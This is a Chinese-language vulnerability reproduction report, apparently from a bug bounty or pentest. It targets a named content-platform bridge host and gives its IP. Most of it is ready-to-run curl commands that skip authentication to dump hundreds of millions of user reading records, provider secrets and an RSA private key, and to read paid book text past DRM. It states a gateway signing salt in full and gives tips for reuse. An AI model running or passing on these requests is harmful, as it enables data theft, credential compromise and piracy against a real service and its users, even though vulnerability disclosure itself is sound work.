# bridge.keledge.com 内部内容网桥完全跳过 API 签名校验 → 免鉴权直通 keledge 全量网关 API

## 前置条件
- 无需任何账号 / 登录态 / 签名参数 / Token，目标 https://bridge.keledge.com（220.181.178.10）可达即可。
- 该网桥为 DCD 内容传输内部网桥，ASP.NET MVC 5.2 网关；/transfer/v1/api/* 路由完全跳过 AppId+SHA1 签名校验。
- 对照证伪：gateway.keledge.com 同一批接口必须携带伪造 SHA1 签名 Token（盐 OI2W_YeeUw%OHutldsad1xae1，AppId=7）才返回 200；bridge 上完全省略签名参数仍 200，证明 bridge 侧签名校验缺失而非「签名可伪造」。

## 复现请求（全部无签名 / 无登录态，直接 curl）

### 1) 读取 3.96 亿条全平台用户阅读行为
```
curl -sk 'https://bridge.keledge.com/transfer/v1/api/history/list'
```
判据：HTTP 200 + {"Success":true,"Code":200,"Data":{"RecordCount":396025744,"ItemList":[{UserId,DeviceToken,ClientIp,OrganizationId,BookName,CreateTime}]}}

### 2) 读取 288 家内容提供方 DCD 平台明文接入凭据
```
curl -sk 'https://bridge.keledge.com/transfer/v1/api/aqr/list'
```
判据：HTTP 200 + RecordCount=288，ItemList 含 AqrId / Secret(明文，<REDACTED>) / SerialNumber(<REDACTED>) / ContentProviderId / VerifyUrl / VerifyPort。

### 3) 免鉴权返回 RSA 私钥
```
curl -sk -X POST 'https://bridge.keledge.com/transfer/rsa/create' -H 'Content-Type: application/x-www-form-urlencoded' -d ''
```
判据：HTTP 200 + Data.PublicKeyPemStr / Data.PrivateKeyPemStr（完整 PEM，<REDACTED>）。

### 4) 仅凭 AppId 读取全量图书元数据
```
curl -sk -X POST 'https://bridge.keledge.com/transfer/Content/Search' -H 'Content-Type: application/x-www-form-urlencoded' -d 'AppId=1&cp=1&ps=5'
```
判据：HTTP 200 + RecordCount=550721，ItemList 为图书元数据。

### 5) 仅凭 AppId 读取任意图书正文（绕过付费 DRM）
```
curl -sk -X POST 'https://bridge.keledge.com/transfer/Content/FullTextSearch' -H 'Content-Type: application/x-www-form-urlencoded' -d 'keyword=语言模型&skuExternalId=P00003-01-66897-Pdf&AppId=1&cp=1&ps=5'
```
判据：HTTP 200 + RecordCount=523，ItemList[].Value 为图书正文段落（如「本书内容包括绪论、语言单元获取…大语言模型智能体…」）。

## 失败常见原因
- 目标不可达：需走记录代理出口，必要时 --resolve bridge.keledge.com:443:220.181.178.10。
- 返回非 200：确认请求带 Host: bridge.keledge.com（网桥按 Host 路由）。
- Content/Search、Content/FullTextSearch 必须 POST + application/x-www-form-urlencoded，GET 会失败。
- 泄漏的真实 Secret/SerialNumber/私钥已脱敏，复用时按结构重新抓取。